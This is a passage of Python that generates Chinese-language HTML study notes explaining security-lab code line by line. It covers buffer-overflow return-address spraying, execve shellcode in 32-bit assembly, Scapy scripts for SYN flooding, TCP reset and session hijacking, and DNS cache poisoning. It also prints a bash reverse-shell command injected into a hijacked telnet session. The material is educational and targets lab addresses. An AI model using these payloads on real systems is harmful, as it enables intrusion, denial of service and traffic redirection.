    ('<code>content[offset:offset+4] = (ret).to_bytes(4, "little")</code>', '同上，在每一个候选偏移处写入相同的 ret。', '这就是“喷洒”：不是找精确 offset，而是覆盖所有候选槽。会同时覆盖 buffer 里的一些 NOP，无所谓——NOP 本来就是滑行区域。'),
    ('<code>assert b"\\x00" not in ...</code>', '再次确认 ret 的 4 个字节不含 0x00。', '因为 strcpy 在 NUL 处截断；选 bufaddr+300 的一个目的，是要让地址字节满足这个限制。'),
    ('<code>with open("badfile", "wb") as f: f.write(content)</code>', '写文件，同 L1。', '长度仍是 517；服务端读取方式一样。'),
  ])}
  <p class="deep-note"><strong>L2 的“为什么”：</strong>当 BUF_SIZE 未知，不能用 <code>offset=(EBP−BUF)+4</code>。因为 32 位地址按 4 字节对齐，返回地址的偏移只可能是 100–212 中的某个 4 倍数，所以在每个候选位置都写 ret。即使多覆盖了 buffer 内容，只要 NOP 雪橇还在，CPU 跳到 <code>buf+300</code> 后仍能滑到末尾的 Shellcode。</p>
</div>
'''


DEEP['lab08'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">这是 32 位 x86 的 NASM 汇编。语序是 <em>Intel 风格</em>：<code>mov 目的, 来源</code>；<code>push 来源</code> 把值压栈，ESP 减小；<code>xor 目的, 来源</code> 是按位异或（同寄存器异或两次得 0）。32 位 Linux 的系统调用通过 <code>int 0x80</code>，调用号在 eax，参数在 ebx/ecx/edx。</p>

  <h4 class="deep-h">mysh.s · 第 1–23 行：32 位 execve 的标准骨架</h4>
  {snippet('lab08-shellcode/code/mysh.s', 1, 23)}
  {table([
    ('<code>section .text</code> / <code>global _start</code>', '声明后面的代码放到 .text 代码段；把 <code>_start</code> 导出为链接器入口符号。', '光有汇编指令不够，链接时要知道从哪个 label 开始执行。'),
    ('<code>_start:</code>', '标签，代表第一条要执行的指令的地址。', '程序的入口点。'),
    ('<code>xor eax, eax</code>（第 6 行）', '<code>xor</code> 对两个操作数做按位异或；寄存器与自己异或，每一位都变 0，所以 eax=0。', '同时得到“0”和后面的空字节来源；x86 里 <code>xor eax,eax</code> 比 <code>mov eax,0</code> 短，而且机器码不含 0x00。'),
    ('<code>push eax</code>（第 7 行）', '<code>push</code> 先把 ESP 减 4，再把 eax 的 4 字节写进栈。此时 eax=0 → 栈顶是 4 个 0 字节。', '这就是 C 字符串的终止符 <code>\\0</code>；没有它，<code>execve</code> 的路径名可能会读进后面的垃圾。'),
    ('<code>push "//sh"</code> / <code>push "/bin"</code>', 'NASM 允许把长度不超过 4 的字符串当立即数 push。每条 push 占 4 字节，于是先把字符串尾部 "//sh" 压栈，再压开头 "/bin"。', '栈从高地址往低增长：先压的 "//sh" 在高地址，后压的 "/bin" 在低地址；从 ESP 读出来正好是 <code>/bin//sh\\0</code>。Linux 把连续斜杠当单斜杠，所以它等同于 /bin/sh。'),
    ('<code>mov ebx, esp</code>', '<code>mov 目的, 来源</code> 把 ESP 的值复制到 EBX；此时 ESP 指向字符串首字节。', '32 位 execve 的第 1 个参数 <code>filename</code> 放在 EBX。'),
    ('<code>push eax</code>（第 13 行）', 'eax 仍是 0 → 再压入一个 NULL，作为 argv 指针数组的结束元素。', '<code>execve(path, argv, envp)</code> 的 argv 是 <code>char*</code> 数组，最后必须是 NULL 指针。'),
    ('<code>push ebx</code> / <code>mov ecx, esp</code>', '把第 10 行保存的字符串指针入栈；ESP 现在指向“argv 的指针数组”。<code>mov ecx,esp</code> 让 ECX 指向它。', '此时从 ESP 往上是：<code>ebx</code>（指向 "/bin//sh"）→ 0（NULL）。所以 argv[0]=路径，argv[1]=NULL。ECX 是 execve 第 2 个参数。'),
    ('<code>xor edx, edx</code>', 'EDX=0。', 'execve 第 3 个参数 <code>envp</code> 传 NULL，表示不带额外环境变量；实验 Shellcode 不依赖环境。'),
    ('<code>mov al, 0x0b</code>', 'EAX 之前为 0，<code>mov al,0x0b</code> 只改最低 8 位：eax=11。<code>0x0b</code> = 11。', '32 位 Linux 的 <code>sys_execve</code> 调用号是 11。必须用 32 位寄存器约定；64 位是 rax=59。'),
    ('<code>int 0x80</code>', '触发 0x80 号软中断，CPU 进入内核，按 eax 调用对应系统调用。', '内核读 ebx=path、ecx=argv、edx=envp。成功后不返回，直接变成 bash 进程；失败才继续执行。'),
  ])}
  <p class="deep-note"><strong>栈的方向（为什么 push 顺序反着来）：</strong>内存高地址 → 低地址，栈向低地址长。C 字符串在内存中必须按“从首字符到尾字符”顺序排列，所以先压结尾 <code>\\0</code>，再压最后 4 个字符，最后压开头；而 argv 数组也是同样，先压 NULL，再压最后一个指针，最后压第一个指针。记住“<strong>先结尾，后开头</strong>”。</p>

  <h4 class="deep-h">mybash.s · 第 5–23 行：避免机器码中的 0x00</h4>
  {snippet('lab08-shellcode/code/mybash.s', 5, 23)}
  {table([
    ('<code>xor eax,eax</code>', '先把 EAX 清零；后面会用 EAX(push 0) 做字符串结尾、argv 结尾和 syscall 号。', '清零同时服务于多处。'),
    ('<code>push byte 0x68</code>', '<code>push byte</code> 用 1 字节立即数 0x68（字符 h）的短指令（操作码 6A 68，不含 0x00）。CPU 按有符号扩展压入 4 字节，低地址第一个字节是 0x68，高 3 字节是 0。', '<code>"h"</code> 是最后一个字符；把这 3 个 0 字节当作字符串的结尾。'),
    ('<code>push "/bas"</code> / <code>push "/bin"</code>', '再按尾部→开头压 4 字节块。', '最终栈内存 = <code>/bin/bash\\0</code>。'),
    ('<code>mov ebx,esp</code> / 后续 argv/envp/execve', '与 mysh.s 的 11–23 行相同：EBX=路径，ECX=argv（push 0 + push ebx），EDX=0，EAX=11，int 0x80。', '这解释了为什么每段 Shellcode 都先 <code>xor eax,eax</code> 再动手：它提供空字节来源，也顺便为 syscall 号清零。'),
  ])}
  <p class="deep-note">这里的 0x00 限制指 <strong>Shellcode 这段会被 strcpy 复制的字节里不能有 NUL</strong>，不是说内存中不能出现 0；恰恰相反，字符串结尾必须有 NUL，但它可以靠 <code>xor eax,eax</code>+<code>push eax</code> 在运行时写出来。</p>

  <h4 class="deep-h">myargv.s · 第 7–36 行：argv 数组的完整顺序</h4>
  {snippet('lab08-shellcode/code/myargv.s', 7, 36)}
  {table([
    ('<code>push eax; push " -la"; push word 0x736c</code>', '先在栈上放 0；再 push 字符串 " -la"（前导空格是 4 字节）；<code>0x736c</code> 是小端 word，内存字节 <code>6c 73</code> = ASCII "ls"。', '从 ESP 读：<code>ls</code> 然后 <code> -la</code> 然后 0 → 字符串 <code>"ls -la\\0"</code>；<code>mov esi,esp</code> 把它的指针存入 esi。'),
    ('<code>push eax; push word 0x632d</code>', '<code>0x632d</code> 小端为 <code>2d 63</code> = "-c"；末尾前面的 EAX=0 是 NUL。', '得到第二个参数字符串 <code>"-c"</code>，指针存 edi。'),
    ('<code>push eax; push "//sh"; push "/bin"; mov ebx,esp</code>', '构造 <code>/bin//sh</code>；指针存 ebx。', '与 mysh 一样；用 // 是为了正好 4 字节块。'),
    ('<code>push eax; push esi; push edi; push ebx; mov ecx,esp</code>', '从右到左：先 NULL，再 <code>"ls -la"</code> 的指针、再 <code>"-c"</code> 的指针、最后 <code>/bin//sh</code> 的指针；<code>mov ecx,esp</code> 指向首指针。', '栈低地址到高地址 = ebx、edi、esi、eax → argv = {"/bin//sh","-c","ls -la",NULL}。若按相反顺序 push，argv[0] 就不是程序名了。'),
    ('<code>xor edx,edx; mov al,0x0b; int 0x80</code>', 'envp=NULL，EAX=11，触发系统调用。', '等价于 C 的 <code>execve("/bin//sh", {"/bin//sh","-c","ls -la",NULL}, NULL)</code>。'),
  ])}

  <h4 class="deep-h">myenv.s · 第 7–25、39–48 行：envp 也是指针数组</h4>
  {snippet('lab08-shellcode/code/myenv.s', 7, 25)}
  {snippet('lab08-shellcode/code/myenv.s', 39, 48)}
  {table([
    ('<code>push eax; push "1234"; push "aaa="; mov esi,esp</code>', '先 NUL、再尾部 "1234"、再开头 "aaa="，内存从低到高 → <code>"aaa=1234\\0"</code>；esi 保存指针。', '环境变量字符串是 <code>KEY=VALUE</code> 形式。'),
    ('<code>push eax; push "5678"; push "bbb="; mov edi,esp</code>', '同理得到 <code>"bbb=5678\\0"</code>，edi 保存指针。', '第二个环境变量。'),
    ('<code>sub esp, 5; mov dword [esp], 0x63636363; mov byte [esp+4], 0x3d</code>', '<code>sub esp,5</code> 在栈顶腾出 5 字节；<code>dword [esp]</code> 写 4 字节 0x63="c" 四次；<code>byte [esp+4]</code> 写 0x3d="="；后面紧接之前压的 "1234" 和 NUL。', '拼出 <code>"cccc=1234\\0"</code> 且不借助含 0 的 8 字节常量；EBP 保存该指针。'),
    ('<code>push eax; push ebp; push edi; push esi; mov edx,esp</code>', '同样逆序把 3 个环境变量指针和 1 个 NULL 入栈，最后 ESP 指向 esi（aaa=...）；刚好得到 envp 数组。', '内存顺序：<code>&"aaa=1234"</code>, <code>&"bbb=5678"</code>, <code>&"cccc=1234"</code>, NULL。edx 是 execve 的第三个参数。'),
    ('<code>mov al,0x0b; int 0x80</code>', 'eax 仍为 0（前面 xor 后没改），置 al=11 后调用。', 'argv 在 ecx；envp 在 edx；路径在 ebx。'),
  ])}

  <h4 class="deep-h">myenv2.s · 第 5–8、36–38 行：call/pop 取数据地址</h4>
  {snippet('lab08-shellcode/code/myenv2.s', 4, 8)}
  {snippet('lab08-shellcode/code/myenv2.s', 36, 38)}
  {table([
    ('<code>jmp short two</code>', '无条件跳到下面的 <code>two:</code> 标签（第 36 行）。', '先跳过 one 的代码，到 two 执行 call。'),
    ('<code>two: call one</code>', '<code>call</code> 把下一条指令的地址（也就是紧跟我们放的数据）压栈，然后跳到 one。', 'call 的返回地址正好等于第 38 行数据的起始地址，这是“位置无关”的取地址办法。'),
    ('<code>one: pop ebx</code>', '<code>pop</code> 从栈顶取出 4 字节放进 ebx，ESP 加回 4。', 'ebx 现在指向 <code>db "/usr/bin/envXPPP"</code> 数据区，不用写死绝对地址。'),
    ('<code>db ...</code> / <code>dd 0x41414141</code>', '<code>db</code> 定义字节（这里是字符串和 X）；<code>dd</code> 定义 4 字节双字（占位，如 0x41414141 = "AAAA"）。', '这些数据就在 Shellcode 指令之后，call/pop 使它可定位。'),
    ('<code>mov byte [ebx+12], al</code> 等', '<code>[ebx+12]</code> 是相对寻址；<code>al</code> 在 xor eax,eax 后是 0，这一行把字符串中用来占位的 X 改成 NUL。', '把相邻的数据切成多个以 0 结尾的字符串/指针数组；后面把 argv/envp 指针写进预留的 dd 位置。'),
  ])}
  <p class="deep-note"><strong>32 位 vs 64 位：</strong>本任务全部是 32 位：<code>eax=11</code>，参数在 <code>ebx/ecx/edx</code>，用 <code>int 0x80</code>。64 位（mybash64.s）改用 <code>rax=59</code>，参数顺序 <code>rdi, rsi, rdx</code>，指令 <code>syscall</code>，不要混用。</p>
</div>
'''


DEEP['lab12'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">四个脚本都用 Scapy：<code>IP(...) / TCP(...)</code> 叠包；<code>pkt[TCP]</code> 取 TCP 层；<code>sniff()</code> 抓包；<code>send()</code> 发三层包。共同的难点是 TCP 序号：<code>seq</code> 是载荷第一个字节的序号，<code>ack</code> 是期望对方发来的下一个字节序号。</p>

  <h4 class="deep-h">synflood.py · 第 10–18 行：随机化哪些字段</h4>
  {snippet('lab12-tcp-ip-attacks/code/synflood.py', 10, 18)}
  {table([
    ('<code>IP(dst="10.9.0.5")</code>', 'IP 层，目的 IP 固定为实验 victim 10.9.0.5；未设 src，随后每轮改 <code>IP.src</code>。', '10.9.0.5 是 lab 的 telnet 服务器，不是可任意攻击的公网主机。'),
    ('<code>TCP(dport=23, flags="S")</code>', '<code>dport=23</code> 是目标端口（Telnet）；<code>flags="S"</code> 只置 SYN。', '23 是实验服务器开放的 telnet 服务，服务进程会处理 SYN。'),
    ('<code>pkt = ip / tcp</code>', '把 IP 层和 TCP 层叠成一个可发送的包对象。', '之后只改 pkt 的字段并反复发送；不需要每次重新构造。'),
    ('<code>while True:</code>', '无限循环，直到 Ctrl+C 或进程被杀。', 'SYN flood 要持续发包，没有终止条件。'),
    ('<code>pkt[IP].src = str(IPv4Address(getrandbits(32)))</code>', '<code>getrandbits(32)</code> 生成 32 个随机位→一个 0..2³²−1 的整数；<code>IPv4Address(...)</code> 转成 IPv4 地址对象；<code>str()</code> 得到点分十进制字符串，赋给 <code>IP.src</code>。', '每轮换一个随机源 IP，让服务器为不同“客户端”创建 TCB；服务器回的 SYN+ACK 发到伪造地址，不会有人回 ACK，半开队列越堆越满。'),
    ('<code>pkt[TCP].sport = getrandbits(16)</code>', '源端口字段取 16 位随机数（0–65535）。', '换源端口使每条 SYN 看起来来自不同连接四元组，而不是同一客户端反复重传。'),
    ('<code>pkt[TCP].seq = getrandbits(32)</code>', 'TCP 序列号也随机成 32 位。', '让每个 SYN 像正常的初始序列号；服务器按 SYN 创建 TCB，不要求之前有连接。'),
    ('<code>send(pkt, verbose=0)</code>', '<code>send()</code> 发三层包（自动走路由）；<code>verbose=0</code> 关闭 Scapy 打印。', '循环中不等待响应，速度尽量快；不完整握手就是攻击的核心。'),
  ])}
  <p class="deep-note"><strong>为何能打满：</strong>服务器收到初始 SYN 时把 TCB 放进“半开连接队列”，等第三次握手 ACK。脚本只发 SYN、从不回 ACK；伪造的源 IP 又让服务器的 SYN+ACK 无人接收。大量不同四元组的半开项占满队列，新的正常 SYN 无法入队。防御是 SYN cookies：服务器把状态编码进 SYN+ACK 的初始序列号，不在队列存半开项。</p>

  <h4 class="deep-h">rst.py · 第 9–19 行：用四元组和窗口内 seq 发 RST</h4>
  {snippet('lab12-tcp-ip-attacks/code/rst.py', 9, 19)}
  {table([
    ('<code>SERVER = "10.9.0.5"</code> / <code>CLIENT = "10.9.0.7"</code>', '服务器/客户端的 IP；这两个常量决定伪造包的方向。', '取自实验环境：10.9.0.5 是 telnet 服务；10.9.0.7 是真实 telnet 客户端。'),
    ('<code>SPORT = 45250</code>', '客户端这一侧的 TCP 源端口，必须来自实际抓包。', 'RST 是连接四元组的一部分；换成另一个端口，服务器会认为不是当前会话的 RST，不生效。'),
    ('<code>SEQ = 923696642</code>', '从抓包得到的、服务器当前期望/接收窗口内的序列号。', '这是针对那一刻连接的实测值；连接再发数据、或换了会话就会过期。这也是为什么容易出现“固定版本失败”。'),
    ('<code>ip = IP(src=CLIENT, dst=SERVER)</code>', 'IP 源地址伪装成客户端，目的地址是服务器。', '服务器只认“客户端 → 服务器”的 RST；如果 src 不写，默认本机攻击者 IP，会被拒绝。'),
    ('<code>tcp = TCP(sport=SPORT, dport=23, flags="R", seq=SEQ)</code>', '<code>sport</code>=客户端端口，<code>dport</code>=23 服务端口；<code>flags="R"</code> 置 RST；<code>seq</code> 用上面的窗口内值。没有设 ack，Scapy 默认 0。', 'RST 不必带 ACK；关键是四元组匹配且 seq 落在接收窗口内。'),
    ('<code>pkt = ip / tcp</code> / <code>ls(pkt)</code>', '<code>/</code> 叠层；<code>ls()</code> 是 Scapy 的列出字段工具（只打印，不发包）。', '可用来肉眼确认改的字段是否生效。'),
    ('<code>send(pkt, verbose=0)</code>', '发送这个伪造的 RST 三层包。', '服务器收到后立即断开 A–B 的 TCP 连接（四层挥手被跳过）。'),
  ])}

  <h4 class="deep-h">hijack.py · 第 19–30 行：嗅探一包，再注入</h4>
  {snippet('lab12-tcp-ip-attacks/code/hijack.py', 19, 30)}
  {table([
    ('<code>sniff(iface=IFACE, filter=..., count=1)[0]</code>', '<code>sniff()</code> 抓包；<code>iface=IFACE</code> 网卡，<code>filter=</code> 是 BPF 语法字符串，<code>count=1</code> 只取一个包就停。返回值是包列表，<code>[0]</code> 取第一个。', '要注入已建立连接，必须等客户端真的发来一个包（比如回车）。<code>count=1</code> 使脚本在抓到一个合法包后立刻继续，减少序号过期。'),
    ('<code>"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23"</code>', 'BPF 过滤：TCP、源地址=客户端、目的地址=服务器、目的端口 23。等价于“客户端发给 telnet 服务器的数据包”。', '只抓客户端→服务器的包；它的 <code>seq</code> 才是客户端下一次发送要接上的序列号，<code>sport</code> 才是要沿用的源端口。'),
    ('<code>sport = pkt[TCP].sport</code>', '读 TCP 层的源端口字段（本次连接的客户端源端口）。', '劫持包必须沿用原连接的这个 sport，服务器才把注入内容当同一会话。'),
    ('<code>seq = pkt[TCP].seq + len(pkt[TCP].payload)</code>', '<code>pkt[TCP].seq</code> 是这段载荷第一个字节的序号；<code>pkt[TCP].payload</code> 是应用载荷（这里是 Telnet 输入的字节），<code>len()</code> 是字节数。<strong>下一个序号 = 首序号 + 载荷长度</strong>。', '若直接复制旧 seq，服务器会认为重叠/过期；必须加到“下一个要接收的字节”。回车字符 <code>\\r\\n</code> 也算在 payload 长度里。'),
    ('<code>ack = pkt[TCP].ack</code>', '读客户端对服务器的确认号，也就是客户端期望从服务器收到的下一个字节序号。', '伪造的客户端→服务器包要带同一个 ack，表示“我仍确认收到这里”；没有服务器的新数据，ack 不必增加。'),
    ('<code>TCP(..., flags="PA", seq=seq, ack=ack)</code>', '<code>flags="PA"</code> 是 PSH+ACK：告诉服务器“数据请尽快交付，并且 ACK 字段有效”。<code>seq</code>/<code>ack</code> 用刚算的两个值。', '不要写 <code>"S"</code>：那不是已有连接的续传。PA 是携带数据的常见报文。'),
    ('<code>... / CMD</code>', '在 IP/TCP 后面用 <code>/</code> 再叠一层 <code>CMD</code>（bytes，如 <code>b"id &gt; /tmp/id.txt\\n"</code>）；成为 TCP 载荷。', '末尾的 <code>\\n</code> 是 Telnet 的“回车/提交”；不带换行命令不会执行。'),
    ('<code>send(...)</code>', '发送三层伪造包。', '包的源 IP/源端口是客户端、seq/ack 对齐，服务器会把它当作客户端继续发送的输入。'),
  ])}

  <h4 class="deep-h">reverseshell.py · 第 11、15–26 行：把命令换成反向 Shell</h4>
  {snippet('lab12-tcp-ip-attacks/code/reverseshell.py', 11, 26)}
  {table([
    ('<code>CMD = b"/bin/bash -i &gt; /dev/tcp/10.9.0.1/9090 0&lt;&amp;1 2&gt;&amp;1\\n"</code>', '<code>b"..."</code> 是 bytes 字面量。命令内容：启动交互式 bash（<code>-i</code>），把 stdout 重定向到 <code>/dev/tcp/10.9.0.1/9090</code>（bash 内置的 TCP 伪文件），再把 stdin 接到 stdout（<code>0&lt;&amp;1</code>），stderr 接到 stdout（<code>2&gt;&amp;1</code>）。', '10.9.0.1 是攻击机/宿主机，9090 是提前 <code>nc -lnv 9090</code> 监听的端口。重定向后 bash 的输入输出来回通过这条 TCP 连接。'),
    ('<code>sniff(...)</code> / <code>seq = pkt.seq + len(payload)</code> / <code>ack = pkt.ack</code>', '与 hijack.py 完全相同的嗅探和序号计算。', '这里 sniffer 抓的是客户端→服务器的包；源端口、seq、ack 都从这一包取。'),
    ('<code>send(IP(src=CLIENT, dst=SERVER) / TCP(..., flags="PA", seq=seq, ack=ack) / CMD)</code>', '与 hijack.py 相同的注入方式，区别只是 TCP 载荷 <code>CMD</code> 改成反向 shell 命令。', '先嗅探的包是客户端向服务器按回车，我们趁此把命令注入服务器方向；服务器会执行并回连攻击机 9090。'),
  ])}
  <p class="deep-note"><strong>远端 shell 与反向 shell：</strong>正向 shell 是你连目标；反向 shell 是目标主动连回你。命令里 <code>0&lt;&amp;1</code> 让 stdin 从同一 socket 读，<code>2&gt;&amp;1</code> 合并 stderr，<code>/dev/tcp</code> 是 bash 的 TCP 客户端。必须先在本机监听 9090，否则连接被拒绝。</p>

  <h4 class="deep-h">rst_auto.py · 第 15–25 行：为什么要自动算 seq</h4>
  {snippet('lab12-tcp-ip-attacks/code/rst_auto.py', 15, 25)}
  <p class="deep-lead"><code>rst.py</code> 的 SPORT/SEQ 是手工填写的，时间一久连接状态变化就会 outdated。这里的 <code>sniff</code> 抓到客户端→服务器的一包后，用和 hijack 相同的公式 <code>seq = pkt[TCP].seq + len(payload)</code> 计算“下一个客户端序号”，立刻设置 <code>flags="R"</code> 发出去。</p>
  {table([
    ('<code>sniff(iface=IFACE, filter=..., count=1)[0]</code>', '抓客户端→服务器、目的端口 23 的下一包（同 hijack）。', '用当前会话现场数据，不用手抄固定常量。'),
    ('<code>seq = pkt[TCP].seq + len(pkt[TCP].payload)</code>', '下一个期望的客户端序号。', '这个值才在服务器当前接收窗口内，避免过期导致 RST 无效。'),
    ('<code>TCP(sport=pkt[TCP].sport, dport=23, flags="R", seq=seq)</code>', '源端口也取抓到的同一连接源端口。', 'RST 的 4 元组必须与当前连接匹配。'),
  ])}
</div>
'''


DEEP['lab13'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">先把 DNS 报文头和记录字段认熟，再读本地三个脚本与远程 <code>attack.c</code>。关键记忆：<code>qr=1</code> 才是应答；<code>id</code> 必须与查询相同；<code>ancount</code>、<code>nscount</code> 是各区的记录条数；<code>DNSRR</code> 的 <code>rrname</code>、<code>type</code>、<code>rdata</code>、<code>ttl</code> 分别是什么。</p>

  <div class="sr-table-wrap"><table class="sr-param-table">
  <thead><tr><th>字段 / 参数</th><th>含义</th><th>在本题里为什么这样设</th></tr></thead>
  <tbody>
  <tr><td><code>DNS(id=...)</code></td><td>DNS 报文头的 16 位事务 ID。</td><td>查询方用 id 把响应和查询配对；本地任务必须 <code>id=pkt[DNS].id</code>；远程攻击要猜它。</td></tr>
  <tr><td><code>qr</code></td><td>0 = 查询，1 = 响应。</td><td>伪造应答必须是 1；查询是 Scapy 抓到的 pkt 原值。</td></tr>
  <tr><td><code>aa</code></td><td>Authoritative Answer，权威应答。</td><td>本地直接骗用户时设为 1；远程 referral 必须 <code>aa=0</code>，BIND 9.16 才当作委派信息处理。</td></tr>
  <tr><td><code>rd</code></td><td>Recursion Desired，期望递归查询。</td><td>响应里通常 <code>rd=0</code>；本地 DNS 自己发查询时才需要递归请求。</td></tr>
  <tr><td><code>qdcount/ancount/nscount/arcount</code></td><td>Question / Answer / Authority / Additional 四个区的记录数量。</td><td>伪造 Answer 时 <code>ancount=1</code>；伪造 NS 委派时 <code>nscount=1</code>；referral 时 <code>ancount=0, nscount=1</code>。</td></tr>
  <tr><td><code>qd=DNSQR(qname=...)</code></td><td>Question 区：要查询的域名，<code>qname</code> 字段。</td><td>要回用户正在查的域名；本地任务可以用 <code>pkt[DNS].qd</code> 原样带回。</td></tr>
  <tr><td><code>DNSRR(rrname=..., type=..., rdata=..., ttl=...)</code></td><td>一条资源记录 RR：<code>rrname</code>=记录属于哪个名字；<code>type</code>=A（IPv4 地址）或 NS（域名服务器）；<code>rdata</code>=记录数据；<code>ttl</code>=可缓存秒数。</td><td>假 A：<code>type="A", rdata=FAKE_IP</code>；假 NS：<code>type="NS", rdata="ns.attacker32.com"</code>；<code>ttl=259200</code>=3 天，让投毒停留更久。</td></tr>
  <tr><td><code>IP(...) / UDP(...) / DNS(...)</code></td><td>Scapy 用 <code>/</code> 从 IP 到 UDP 再到 DNS 叠层；<code>pkt[IP]</code>、<code>pkt[UDP]</code>、<code>pkt[DNS]</code> 取对应层。</td><td>DNS 查询/响应通常走 UDP 53；<code>pkt[IP].dst</code> 等用点号取字段。</td></tr>
  <tr><td><code>UDP(sport=53, dport=f)</code></td><td>UDP 源端口/目的端口。</td><td>客户端的查询目标端口是 53；响应目的端口要填回查询方的临时源端口 <code>sport</code>。</td></tr>
  <tr><td><code>chksum=0</code></td><td>IP/UDP 校验和字段设为 0（占位）。</td><td>构造模板时源 IP 还会被 C 程序改；等真正发送前由内核重算（三层）或由 <code>attack.c</code> 自己重算（二层）。</td></tr>
  </tbody></table></div>

  <h4 class="deep-h">spoof_dns_task1.py · 第 19–48 行：只骗用户机</h4>
  {snippet('lab13-dns-spoofing/code/spoof_dns_task1.py', 19, 48)}
  {table([
    ('<code>IFACE = "br-xxxxxxxxxxxx"</code>', '要嗅探/发送的网桥接口名；实际运行要先用 <code>ip -br addr</code> 查 10.9.0.0/24 的网桥名替换。', '占位符不是可用的网卡名；写错 sniff 抓不到包或 send 失败。'),
    ('<code>FAKE_IP = "1.2.3.4"</code>', '想让用户解析到的假 IPv4。', '1.2.3.4 是示例伪地址，不是目标；重点看它被放进哪个字段。'),
    ('<code>def spoof_dns(pkt)</code>', '回调函数：sniff 每抓到一包就调用它，pkt 是抓到的包对象。', '不是手动调；由第 48 行 <code>prn=spoof_dns</code> 注册。'),
    ('<code>DNS in pkt</code>', '测试 pkt 是否有 DNS 层；<code>in</code> 判断层是否存在。', '过滤非 DNS 包，避免对别的协议取错字段。'),
    ('<code>pkt[DNS].qd is not None</code>', 'DNS 问题区是否有内容；<code>is not None</code> 判断不为 Python None。', '避免对空问题区访问 qname。'),
    ('<code>b"www.example.com" in pkt[DNS].qd.qname</code>', '<code>qname</code> 是 bytes 类型，所以用 bytes 字面量 <code>b"..."</code> 做子串查找。', '只骗指定域名；lib 里用户 dig 的就是 www.example.com。'),
    ('<code>IP(src=pkt[IP].dst, dst=pkt[IP].src)</code>', '构造应答 IP 层，源地址=原查询目的（本地 DNS 10.9.0.53），目的地址=原查询源（用户 10.9.0.5）；<code>pkt[IP].dst</code> 是字段读取。', '要冒充 DNS 服务器回给用户；源/目的必须与查询相反。'),
    ('<code>UDP(sport=53, dport=pkt[UDP].sport)</code>', '应答 UDP 层：源端口 53（DNS 服务端口），目的端口=用户查询时的临时源端口。', '只换 IP 不够，UDP 端口也必须互换；用户系统才会把包交给发出查询的 socket。'),
    ('<code>DNSRR(rrname=pkt[DNS].qd.qname, type="A", ttl=259200, rdata=FAKE_IP)</code>', '构造一条 Answer：记录所有者=查询域名，类型 A（IPv4 地址），值是假 IP，TTL 3 天。', '让用户收到一个看起来正常的 A 记录。'),
    ('<code>DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1, qdcount=1, ancount=1, nscount=0, arcount=0, qd=pkt[DNS].qd, an=ans)</code>', '构造 DNS 报文头和各区：同事务 ID、qr=1、aa=1、1 个 question、1 个 answer，问题区原样带回。', '事务 ID 不同会被丢弃；<code>qdcount</code> 必须和 <code>qd</code> 的数量一致。'),
    ('<code>send(ip / udp / dns, verbose=0)</code>', '三层发送这个伪造 DNS 应答。', '只要它比真正 DNS 应答先到，dig 就接受；本任务只骗用户机，不进入 DNS 缓存。'),
    ('<code>sniff(iface=IFACE, filter="udp and src host 10.9.0.5 and dst port 53", prn=spoof_dns)</code>', '嗅探过滤：UDP、源地址用户 10.9.0.5、目的端口 53；<code>prn</code> 对每个匹配包调用回调。未设 <code>count</code> 所以一直抓。', '只抓用户→DNS 的查询；这样不知道 DNS 出站查询也能直接抢先回用户。'),
  ])}

  <h4 class="deep-h">spoof_dns_task2.py · 第 20–46 行：投毒本地 DNS 的 Answer 缓存</h4>
  {snippet('lab13-dns-spoofing/code/spoof_dns_task2.py', 20, 46)}
  {table([
    ('<code>sniff(... filter="udp and src host 10.9.0.53 and dst port 53")</code>', '嗅探的是<strong>本地 DNS 服务器</strong> 10.9.0.53 发往上游权威服务器的出站查询，而不是用户的查询。', '要骗本地 DNS 把假答案写进缓存，必须冒充上游权威服务器回复它。'),
    ('<code>ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)</code>', '源=查询的目的（上游权威服务器），目的=查询的源（本地 DNS）。', '与 Task1 的交换逻辑相同，但这次“对方”是本地 DNS。'),
    ('<code>udp = UDP(sport=53, dport=pkt[UDP].sport)</code>', '回给本地 DNS 的源端口 53，目的端口=本地 DNS 出站查询的源端口（实验固定 33333）。', '本地 DNS 只认“发给自己的 33333 端口、来自 53 的回答”；端口要匹配。'),
    ('<code>DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1, qdcount=1, ancount=1, ...)</code>', '与 Task1 相同的应答头，事务 ID 跟本地 DNS 的出站查询相同，1 个 Answer。', '本地 DNS 认为是权威服务器回了它刚刚发的查询，于是接受并缓存。'),
    ('<code>ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A", ttl=259200, rdata=FAKE_IP)</code>', '仍是一条指向假 IP 的 A 记录，TTL 259200 秒=3 天。', 'TTL 决定缓存保留多久，大 TTL 让投毒更持久；实验成功后可观察多台用户都被导向假 IP。'),
  ])}
  <p class="deep-note">Task1 和 Task2 的核心区别：Task1 嗅“用户→DNS”、回给用户；Task2 嗅“DNS→上游”、回给 DNS。前者只影响当前用户，后者写进本地递归 DNS 缓存，所有查该域的客户端都会拿到假答案。</p>

  <h4 class="deep-h">spoof_dns_task3.py · 第 27–44 行：在 Authority 段投 NS</h4>
  {snippet('lab13-dns-spoofing/code/spoof_dns_task3.py', 27, 44)}
  {table([
    ('<code>ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A", ttl=259200, rdata=FAKE_IP)</code>', 'A 记录：把 www.example.com 解析到假 IP（和 Task2 一样）。', '先让当前域名有一个假答案。'),
    ('<code>ns = DNSRR(rrname="example.com", type="NS", ttl=259200, rdata=NS_NAME)</code>', 'NS 记录：<code>rrname="example.com"</code> 是 zone 名（不是 www），<code>type="NS"</code> 表示域名服务器，<code>rdata="ns.attacker32.com"</code> 是攻击者控制的 NS 名，TTL 3 天。', '记录所有者用 zone 名 example.com；如果写成 www.example.com 就变成另一条不同的记录。'),
    ('<code>DNS(..., ancount=1, nscount=1, ..., an=ans, ns=ns)</code>', '同一 DNS 应答同时带 1 条 Answer 和 1 条 Authority 记录，<code>nscount</code> 必须与 <code>ns</code> 数量一致。', '本地 DNS 会把 example.com 的 NS 委派也缓存；之后解析该域任何子域都会先去攻击者指定的 NS，整域被劫持。'),
  ])}

  <h4 class="deep-h">gen_dns_response.py · 第 24–40 行：远程攻击的 referral 模板</h4>
  {snippet('lab13-dns-spoofing/code/gen_dns_response.py', 24, 40)}
